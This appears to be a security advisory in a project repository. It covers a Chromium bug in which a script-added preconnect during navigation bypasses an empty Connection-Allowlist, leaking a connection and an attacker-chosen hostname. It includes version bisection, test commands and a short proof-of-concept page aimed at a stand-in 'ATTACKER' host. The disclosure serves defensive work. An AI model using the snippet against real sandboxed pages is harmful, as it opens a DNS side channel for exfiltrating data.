# Connection-allowlist leak: script-added preconnect during navigation

**Status:** fixed in Chromium between stable 156 and canary 159 (found 2026-11-03,
confirmed fixed in the dev/canary line the same day). Still present in current
stable, so still worth filing/tracking upstream until the fix reaches stable.

**Re-verified 2026-11-03 on Chrome 156.0.8078.79** — the latest *stable* Linux
release at the time of writing (per the Chrome version-history API). Still leaks:
`FAIL chrome custom/preconnect-navigation.html: tcp | netlog` (socket reached the
attacker listener + recorded in Chrome's own netlog; no `tcp-data`, so still no
bytes sent — only the connection and the attacker-chosen hostname).

**Fix boundary: 156 leaks, 157 does not** (bisected 2026-11-03 against Chrome for
Testing 157.0.8092.0 — `isolated 0`, with the egress control `fetch` firing
`control 2/2`). So the minimum browser version with full isolation is **Chromium
157**. The gateway now **fails closed**: the GET shell handler refuses (HTTP 403,
no ticket issued, no app frame) when `Sec-CH-UA` reports a Chromium brand below
`GW_MIN_CHROMIUM` (default 157), or sends no Chromium `Sec-CH-UA` at all. See
`gateway.mjs` `chromiumMajor` and the 403 branch. NOTE: no current *stable* browser
meets this yet (stable is 156), so with the default threshold the gateway blocks
all stable browsers until the fix promotes to stable; lower `GW_MIN_CHROMIUM` only
if you accept the residual leak.

**Tested 2026-11-03 on Chrome for Testing 159.0.8139.2 (canary — the latest
*unstable* build; dev was 159.0.8130.0): DOES NOT reproduce.** The isolated setup
reports `isolated 0` and the run exits 0. This is a true non-reproduction, not a
blocked-egress artifact: in the same harness/host a positive egress control
(builtin `fetch` in the permissive `control` setup) fired `control 2/2`, proving
the canary build still reaches the attacker TCP listener and the tcp/netlog
evidence pipeline works. So the preconnect-during-navigation socket is simply no
longer issued past the allowlist in 159.

**Edge mirrors Chrome exactly** (both Chromium):
- **Stable Edge 156.0.4314.50: still leaks** (`isolated 1`, FAIL).
- **Edge Dev 158.0.4357.0 (latest unstable on Linux — no Canary channel there):
  DOES NOT reproduce** (`isolated 0`, exit 0), with the same positive egress control
  passing (`fetch` → `control 2/2`). So the Chromium-level fix is already in the 158
  Edge dev line; expect it in Edge/Chrome stable once 157+ promotes.

Environment note: nixpkgs only packages stable Chrome (156), so the canary was the
official Chrome-for-Testing linux64 build run under a `buildFHSEnv` wrapper on this
NixOS host. Playwright 1.59's bundled `chromium-tip-of-tree` is 148 — older than
current stable — so it is useless for "latest unstable" and was not used.

## Summary

A document served with `Connection-Allowlist: ()` is supposed to make no network
connections. It does not hold: a `<link rel="preconnect">` **added by script at the
moment the document navigates** opens a TCP connection (and, off loopback, a DNS
lookup) to an arbitrary attacker-chosen host. The empty allowlist does not block it.

This is a side channel, not a full exfiltration: no request path or body is sent, so
the socket carries only the connection itself and the hostname. But the hostname is
attacker-controlled, which is the classic DNS-exfiltration channel — data encoded into
DNS labels, one lookup at a time.

## What triggers it

Observed in the `isolated` setup (`<iframe sandbox="allow-scripts">` on its own origin,
`Connection-Allowlist: ()`, strict CSP including `sandbox allow-scripts`):

- A **static** `<link rel="preconnect">` in the served HTML: **blocked** (no leak).
- **Navigation alone** (`location.href = attacker`): **blocked** (no leak).
- **Script-added preconnect alone** (`createElement('link')`, no navigation): **blocked**.
- **Script-added preconnect WHILE the frame navigates**: **leaks, reliably (6/6, 15/15).**

The dependence on navigation points to a race during navigation teardown: the preconnect
is issued as the document is being destroyed and escapes allowlist enforcement.

## Reproduction

In this repo:

```
# served as the isolated application source:
attacks/preconnect-navigation.html
nix develop --command env ATTACK_FILTER=custom/preconnect-navigation ONLY_SETUP=isolated CONCURRENCY=1 npm test
```

The run exits nonzero with `FAIL ... custom/preconnect-navigation.html: tcp | netlog`.
Evidence is `tcp` (a socket reached the attacker listener) and `netlog` (Chrome's own
network log recorded the connection to the attacker host); there is no `tcp-data`, i.e.
no bytes were sent over the socket.

Minimal page (attacker host is attacker-controlled):

```html
<script>
location.href = 'http://ATTACKER/navigate';
const link = document.createElement('link');
link.rel = 'preconnect';
link.href = 'http://ATTACKER';
document.head.appendChild(link);
</script>
```

Reproduced on current Chrome and Edge, on Linux and on Windows.

## What does NOT fix it (tested in the faithful nested setup)

Every header/CSP the gateway can set still leaked 6/6:

| Lever | Result |
|---|---|
| `Connection-Allowlist: ()` (baseline) | leaks |
| CSP `connect-src 'none'` | leaks |
| CSP `prefetch-src 'none'` | leaks |
| `Cross-Origin-Embedder-Policy: require-corp` | leaks |
| `Document-Isolation-Policy: isolate-and-require-corp` | leaks |

The sandbox is already minimal (`allow-scripts`), content-rewriting cannot catch a
dynamically-created element, and the wrapper is not a security control. There is no
response header or CSP directive that governs a speculative preconnect socket, so this
cannot be closed from the gateway alone with current web primitives.

## Mitigations outside nullegress

- A browser policy that disables network prediction / preconnect (`NetworkPredictionOptions`),
  enforced through device management. This works but breaks the "no browser settings" premise.
- Locking down the deployment's own DNS/network egress so a leaked preconnect resolves nowhere.

## Why it matters

`Connection-Allowlist: ()` is the single load-bearing control in this design; CSP and the
sandbox are described by Chromium as defence-in-depth only. A gap in the allowlist is
therefore a gap in the whole guarantee, which is why this is filed rather than papered over.
